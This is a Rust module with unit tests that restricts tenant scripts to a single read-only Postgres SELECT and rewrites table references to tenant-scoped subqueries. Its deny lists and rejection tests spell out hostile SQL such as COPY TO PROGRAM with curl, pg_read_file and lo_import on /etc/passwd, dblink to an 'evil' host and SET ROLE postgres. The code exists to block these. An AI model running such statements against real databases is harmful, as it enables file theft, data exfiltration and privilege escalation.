//! Parser-based guard for `ctx.db.query`: tenant scripts may run exactly one read-only `SELECT`.
//!
//! The guard is one layer of three. The statement also runs inside a savepoint with
//! `transaction_read_only = on` and a statement timeout, and every referenced relation must be a
//! tenant table with forced row-level security (checked against `pg_class` at run time by the host
//! bridge). The parser rejects shapes Postgres would otherwise accept inside a read-only
//! transaction but that escape the relation check: functions that execute SQL text, file and large
//! object access, session settings, sequences, and catalog functions.

use std::collections::BTreeSet;
use std::ops::ControlFlow;

use sqlparser::ast::{
    Expr, ObjectName, Query, SetExpr, Statement, TableFactor, Visit, Visitor,
};
use sqlparser::dialect::PostgreSqlDialect;
use sqlparser::parser::Parser;

/// Longest SQL text accepted from a script.
pub const MAX_SCRIPT_SQL_BYTES: usize = 16 * 1024;

/// Relation name prefixes that belong to the platform, never to a tenant package.
const RESERVED_RELATION_PREFIXES: &[&str] = &["_bos", "_system", "pg_", "sql_"];

/// Function name prefixes refused in script SQL.
const DENIED_FUNCTION_PREFIXES: &[&str] = &["pg_", "lo_", "dblink", "binary_upgrade_", "txid_"];

/// Function names refused in script SQL. Most of these run SQL text (and so bypass the relation
/// check), touch the file system or session state, or write through sequences.
const DENIED_FUNCTIONS: &[&str] = &[
    "set_config",
    "current_setting",
    "nextval",
    "setval",
    "currval",
    "lastval",
    "loread",
    "lowrite",
    "query_to_xml",
    "query_to_xmlschema",
    "query_to_xml_and_xmlschema",
    "cursor_to_xml",
    "cursor_to_xmlschema",
    "table_to_xml",
    "table_to_xmlschema",
    "table_to_xml_and_xmlschema",
    "schema_to_xml",
    "schema_to_xmlschema",
    "schema_to_xml_and_xmlschema",
    "database_to_xml",
    "database_to_xmlschema",
    "database_to_xml_and_xmlschema",
    "ts_stat",
    "ts_rewrite",
    "version",
    "inet_server_addr",
    "inet_server_port",
    "inet_client_addr",
    "inet_client_port",
];

/// Table-valued functions a script may use in `FROM`.
const ALLOWED_TABLE_FUNCTIONS: &[&str] = &[
    "generate_series",
    "unnest",
    "jsonb_array_elements",
    "jsonb_array_elements_text",
    "jsonb_each",
    "jsonb_each_text",
    "jsonb_to_recordset",
    "jsonb_to_record",
    "json_array_elements",
    "json_array_elements_text",
    "json_each",
    "json_each_text",
    "regexp_matches",
    "regexp_split_to_table",
    "string_to_table",
];

/// A statement that passed the parser guard.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct GuardedSelect {
    /// The statement text, trimmed and without a trailing semicolon.
    pub sql: String,
    /// Unqualified relation names the statement reads, folded the way Postgres folds them.
    pub relations: BTreeSet<String>,
    /// Names introduced by `WITH`. Each must not shadow a real relation (checked by the caller),
    /// so a reference to one of these names is always the CTE.
    pub cte_names: BTreeSet<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, thiserror::Error)]
#[error("{0}")]
pub struct SqlGuardError(pub String);

fn refuse<T>(msg: impl Into<String>) -> Result<T, SqlGuardError> {
    Err(SqlGuardError(msg.into()))
}

/// Parse `sql` and accept it only when it is exactly one read-only `SELECT`.
pub fn guard_select(sql: &str) -> Result<GuardedSelect, SqlGuardError> {
    if sql.len() > MAX_SCRIPT_SQL_BYTES {
        return refuse(format!(
            "ctx.db.query SQL is {} bytes; the limit is {} bytes",
            sql.len(),
            MAX_SCRIPT_SQL_BYTES
        ));
    }
    let statements = Parser::parse_sql(&PostgreSqlDialect {}, sql)
        .map_err(|e| SqlGuardError(format!("ctx.db.query could not parse the SQL: {e}")))?;
    if statements.len() != 1 {
        return refuse(format!(
            "ctx.db.query runs exactly one statement, got {}",
            statements.len()
        ));
    }
    let statement = &statements[0];
    let Statement::Query(query) = statement else {
        return refuse("ctx.db.query only runs SELECT statements; use the typed table APIs to write");
    };

    let mut visitor = GuardVisitor::default();
    if let ControlFlow::Break(err) = query.visit(&mut visitor) {
        return Err(err);
    }
    let relations = visitor
        .relations
        .into_iter()
        .filter(|r| !visitor.cte_names.contains(r))
        .collect::<BTreeSet<_>>();
    for rel in &relations {
        if RESERVED_RELATION_PREFIXES.iter().any(|p| rel.starts_with(p))
            || rel == "information_schema"
        {
            return refuse(format!(
                "ctx.db.query cannot read platform relation '{rel}'"
            ));
        }
    }
    for cte in &visitor.cte_names {
        if RESERVED_RELATION_PREFIXES.iter().any(|p| cte.starts_with(p)) {
            return refuse(format!("ctx.db.query cannot name a WITH query '{cte}'"));
        }
    }
    Ok(GuardedSelect {
        sql: sql.trim().trim_end_matches(';').trim().to_string(),
        relations,
        cte_names: visitor.cte_names,
    })
}

/// Re-parse a guarded statement and replace every base-table reference with a derived table
/// produced by `scoped(name)` (a parenthesised `SELECT` that filters to the caller's tenant).
/// The replacement keeps the original alias, or uses the table name as the alias, so column
/// references in the rest of the statement still resolve. CTE references and table functions
/// are left alone.
pub fn rewrite_scoped(
    guarded: &GuardedSelect,
    scoped: &dyn Fn(&str) -> Result<String, SqlGuardError>,
) -> Result<String, SqlGuardError> {
    let dialect = PostgreSqlDialect {};
    let mut statements = Parser::parse_sql(&dialect, &guarded.sql)
        .map_err(|e| SqlGuardError(format!("ctx.db.query could not parse the SQL: {e}")))?;
    let Some(Statement::Query(query)) = statements.first_mut() else {
        return refuse("ctx.db.query only runs SELECT statements");
    };
    let mut rewriter = ScopeRewriter {
        scoped,
        skip: guarded.cte_names.iter().cloned().collect(),
        dialect,
    };
    if let ControlFlow::Break(err) = sqlparser::ast::VisitMut::visit(query.as_mut(), &mut rewriter)
    {
        return Err(err);
    }
    Ok(query.to_string())
}

struct ScopeRewriter<'a> {
    scoped: &'a dyn Fn(&str) -> Result<String, SqlGuardError>,
    skip: BTreeSet<String>,
    dialect: PostgreSqlDialect,
}

impl ScopeRewriter<'_> {
    fn derived_for(
        &self,
        name: &str,
        alias: Option<&sqlparser::ast::TableAlias>,
    ) -> Result<TableFactor, SqlGuardError> {
        let sub = (self.scoped)(name)?;
        let wrapper = format!("SELECT 1 FROM {sub} AS \"{}\"", name.replace('"', "\"\""));
        let parsed = Parser::parse_sql(&self.dialect, &wrapper)
            .map_err(|e| SqlGuardError(format!("tenant scope rewrite failed: {e}")))?;
        let factor = parsed
            .into_iter()
            .next()
            .and_then(|s| match s {
                Statement::Query(q) => match *q.body {
                    SetExpr::Select(select) => {
                        select.from.into_iter().next().map(|twj| twj.relation)
                    }
                    _ => None,
                },
                _ => None,
            })
            .ok_or_else(|| SqlGuardError("tenant scope rewrite produced no table".to_string()))?;
        match factor {
            TableFactor::Derived {
                subquery,
                alias: generated,
                ..
            } => Ok(TableFactor::Derived {
                lateral: false,
                subquery,
                alias: alias.cloned().or(generated),
                sample: None,
            }),
            _ => refuse("tenant scope rewrite produced an unexpected FROM item"),
        }
    }
}

impl sqlparser::ast::VisitorMut for ScopeRewriter<'_> {
    type Break = SqlGuardError;

    fn post_visit_table_factor(&mut self, factor: &mut TableFactor) -> ControlFlow<Self::Break> {
        let TableFactor::Table {
            name,
            alias,
            args: None,
            ..
        } = factor
        else {
            return ControlFlow::Continue(());
        };
        let table = match single_name(name, "relation") {
            Ok(t) => t,
            Err(e) => return ControlFlow::Break(e),
        };
        if self.skip.contains(&table) {
            return ControlFlow::Continue(());
        }
        match self.derived_for(&table, alias.as_ref()) {
            Ok(replacement) => {
                *factor = replacement;
                ControlFlow::Continue(())
            }
            Err(e) => ControlFlow::Break(e),
        }
    }
}

fn fold_ident(ident: &sqlparser::ast::Ident) -> String {
    if ident.quote_style.is_some() {
        ident.value.clone()
    } else {
        ident.value.to_ascii_lowercase()
    }
}

/// Single unqualified name, or an error for schema-qualified and dialect-function names.
fn single_name(name: &ObjectName, what: &str) -> Result<String, SqlGuardError> {
    if name.0.len() != 1 {
        return refuse(format!(
            "ctx.db.query does not allow schema-qualified {what} '{name}'"
        ));
    }
    match name.0[0].as_ident() {
        Some(ident) => Ok(fold_ident(ident)),
        None => refuse(format!("ctx.db.query does not allow {what} '{name}'")),
    }
}

fn check_function_name(name: &str) -> Result<(), SqlGuardError> {
    let lower = name.to_ascii_lowercase();
    if DENIED_FUNCTIONS.contains(&lower.as_str())
        || DENIED_FUNCTION_PREFIXES.iter().any(|p| lower.starts_with(p))
    {
        return refuse(format!("ctx.db.query does not allow function '{name}'"));
    }
    Ok(())
}

#[derive(Default)]
struct GuardVisitor {
    relations: BTreeSet<String>,
    cte_names: BTreeSet<String>,
    table_functions: BTreeSet<String>,
}

impl Visitor for GuardVisitor {
    type Break = SqlGuardError;

    fn pre_visit_query(&mut self, query: &Query) -> ControlFlow<Self::Break> {
        if !query.locks.is_empty() {
            return ControlFlow::Break(SqlGuardError(
                "ctx.db.query does not allow row locks (FOR UPDATE / FOR SHARE)".to_string(),
            ));
        }
        if query.for_clause.is_some() || query.settings.is_some() || query.format_clause.is_some()
        {
            return ControlFlow::Break(SqlGuardError(
                "ctx.db.query does not allow FOR/SETTINGS/FORMAT clauses".to_string(),
            ));
        }
        if !query.pipe_operators.is_empty() {
            return ControlFlow::Break(SqlGuardError(
                "ctx.db.query does not allow pipe operators".to_string(),
            ));
        }
        if let Some(with) = &query.with {
            for cte in &with.cte_tables {
                self.cte_names.insert(fold_ident(&cte.alias.name));
            }
        }
        if let Err(e) = check_set_expr(&query.body) {
            return ControlFlow::Break(e);
        }
        ControlFlow::Continue(())
    }

    fn pre_visit_table_factor(&mut self, factor: &TableFactor) -> ControlFlow<Self::Break> {
        let result = match factor {
            TableFactor::Table { name, args, .. } => {
                if args.is_some() {
                    single_name(name, "table function").and_then(|fname| {
                        if ALLOWED_TABLE_FUNCTIONS.contains(&fname.as_str()) {
                            self.table_functions.insert(fname);
                            Ok(())
                        } else {
                            refuse(format!(
                                "ctx.db.query does not allow table function '{fname}'"
                            ))
                        }
                    })
                } else {
                    Ok(())
                }
            }
            TableFactor::Function { name, .. } => {
                single_name(name, "table function").and_then(|fname| {
                    if ALLOWED_TABLE_FUNCTIONS.contains(&fname.as_str()) {
                        self.table_functions.insert(fname);
                        Ok(())
                    } else {
                        refuse(format!(
                            "ctx.db.query does not allow table function '{fname}'"
                        ))
                    }
                })
            }
            TableFactor::Derived { .. }
            | TableFactor::NestedJoin { .. }
            | TableFactor::UNNEST { .. }
            | TableFactor::JsonTable { .. } => Ok(()),
            other => refuse(format!(
                "ctx.db.query does not allow the FROM item '{other}'"
            )),
        };
        match result {
            Ok(()) => ControlFlow::Continue(()),
            Err(e) => ControlFlow::Break(e),
        }
    }

    fn pre_visit_relation(&mut self, relation: &ObjectName) -> ControlFlow<Self::Break> {
        match single_name(relation, "relation") {
            Ok(name) => {
                if !self.table_functions.contains(&name) {
                    self.relations.insert(name);
                }
                ControlFlow::Continue(())
            }
            Err(e) => ControlFlow::Break(e),
        }
    }

    fn pre_visit_expr(&mut self, expr: &Expr) -> ControlFlow<Self::Break> {
        if let Expr::Function(func) = expr {
            let checked = single_name(&func.name, "function").and_then(|n| check_function_name(&n));
            if let Err(e) = checked {
                return ControlFlow::Break(e);
            }
        }
        ControlFlow::Continue(())
    }
}

fn check_set_expr(body: &SetExpr) -> Result<(), SqlGuardError> {
    match body {
        SetExpr::Select(select) => {
            if select.into.is_some() {
                return refuse("ctx.db.query does not allow SELECT INTO");
            }
            Ok(())
        }
        SetExpr::Query(_) | SetExpr::Values(_) => Ok(()),
        SetExpr::SetOperation { left, right, .. } => {
            check_set_expr(left)?;
            check_set_expr(right)
        }
        SetExpr::Insert(_) | SetExpr::Update(_) | SetExpr::Delete(_) | SetExpr::Merge(_) => {
            refuse("ctx.db.query does not allow data-modifying statements, including inside WITH")
        }
        SetExpr::Table(_) => refuse("ctx.db.query does not allow the TABLE command; use SELECT"),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn rels(sql: &str) -> Vec<String> {
        guard_select(sql)
            .unwrap_or_else(|e| panic!("{sql}: {e}"))
            .relations
            .into_iter()
            .collect()
    }

    #[test]
    fn accepts_plain_select_with_params_joins_and_ctes() {
        assert_eq!(rels("SELECT * FROM customer WHERE no = $1"), vec!["customer"]);
        assert_eq!(
            rels("SELECT c.no, SUM(l.amount) FROM customer c JOIN sales_line l ON l.customer_no = c.no GROUP BY c.no;"),
            vec!["customer", "sales_line"]
        );
        assert_eq!(
            rels("WITH open AS (SELECT * FROM sales_header WHERE status = 'open') SELECT count(*) FROM open"),
            vec!["sales_header"]
        );
        assert_eq!(rels("SELECT x FROM generate_series(1, 3) AS g(x)"), Vec::<String>::new());
        assert_eq!(
            rels("SELECT * FROM item WHERE no IN (SELECT item_no FROM \"Sales_Line\")"),
            vec!["Sales_Line", "item"]
        );
    }

    #[test]
    fn rejects_writes_multiple_statements_and_ddl() {
        for sql in [
            "UPDATE customer SET name = 'x'",
            "DELETE FROM customer",
            "INSERT INTO customer (no) VALUES ('1')",
            "SELECT 1; SELECT 2",
            "SELECT 1; DROP TABLE customer",
            "DROP TABLE customer",
            "SET ROLE postgres",
            "COPY customer TO PROGRAM 'curl evil'",
            "WITH d AS (DELETE FROM customer RETURNING *) SELECT * FROM d",
            "WITH u AS (UPDATE customer SET name = 'x' RETURNING *) SELECT * FROM u",
            "SELECT * INTO stolen FROM customer",
            "SELECT * FROM customer FOR UPDATE",
            "TABLE customer",
            "EXPLAIN ANALYZE SELECT 1",
            "BEGIN",
        ] {
            assert!(guard_select(sql).is_err(), "must refuse: {sql}");
        }
    }

    #[test]
    fn rejects_denied_functions_anywhere() {
        for sql in [
            "SELECT pg_read_file('/etc/passwd')",
            "SELECT pg_sleep(10)",
            "SELECT * FROM customer WHERE pg_sleep(1) IS NULL",
            "SELECT set_config('bos.current_tenant_id', 'x', true)",
            "SELECT current_setting('bos.current_tenant_id')",
            "SELECT lo_import('/etc/passwd')",
            "SELECT dblink('host=evil', 'select 1')",
            "SELECT query_to_xml('select * from _bos_users', true, true, '')",
            "SELECT nextval('seq')",
            "SELECT (SELECT pg_ls_dir('.'))",
            "SELECT * FROM dblink('x', 'y') AS t(a int)",
            "SELECT public.my_fn()",
            "SELECT PG_READ_FILE('x')",
        ] {
            assert!(guard_select(sql).is_err(), "must refuse: {sql}");
        }
    }

    #[test]
    fn rejects_platform_and_qualified_relations() {
        for sql in [
            "SELECT * FROM _bos_users",
            "SELECT * FROM \"_bos_users\"",
            "SELECT * FROM pg_authid",
            "SELECT * FROM pg_catalog.pg_class",
            "SELECT * FROM public.customer",
            "SELECT * FROM information_schema.tables",
            "SELECT * FROM customer WHERE EXISTS (SELECT 1 FROM _system_privileged_audit_log)",
            "SELECT * FROM _BOS_TENANTS",
        ] {
            assert!(guard_select(sql).is_err(), "must refuse: {sql}");
        }
    }

    #[test]
    fn rewrite_wraps_every_base_table_and_keeps_aliases() {
        let guarded = guard_select(
            "WITH o AS (SELECT * FROM sales_header) SELECT c.no, customer.name FROM customer c \
             JOIN o ON o.customer_no = c.no, customer WHERE c.no IN (SELECT no FROM item)",
        )
        .expect("guard");
        let scoped = |name: &str| -> Result<String, SqlGuardError> {
            Ok(format!("(SELECT * FROM \"{name}\" AS t WHERE t.\"_tenant_id\" = 'T')"))
        };
        let out = rewrite_scoped(&guarded, &scoped).expect("rewrite");
        assert!(out.contains("FROM \"sales_header\" AS t WHERE"), "{out}");
        // sqlparser prints the alias as written, so `customer c` stays without `AS`.
        assert!(out.contains("FROM \"customer\" AS t WHERE t.\"_tenant_id\" = 'T') c "), "{out}");
        assert_eq!(out.matches("\"_tenant_id\" = 'T'").count(), 4, "every base table is tenant scoped: {out}");
        assert!(out.contains("AS \"customer\""), "{out}");
        assert!(out.contains("FROM \"item\" AS t WHERE"), "{out}");
        assert!(!out.contains("FROM \"o\""), "CTE references are not rewritten: {out}");
        assert!(guard_select(&out).is_ok(), "rewritten SQL stays a valid single SELECT: {out}");
    }

    #[test]
    fn rejects_oversized_sql() {
        let sql = format!("SELECT '{}'", "a".repeat(MAX_SCRIPT_SQL_BYTES));
        assert!(guard_select(&sql).is_err());
    }
}
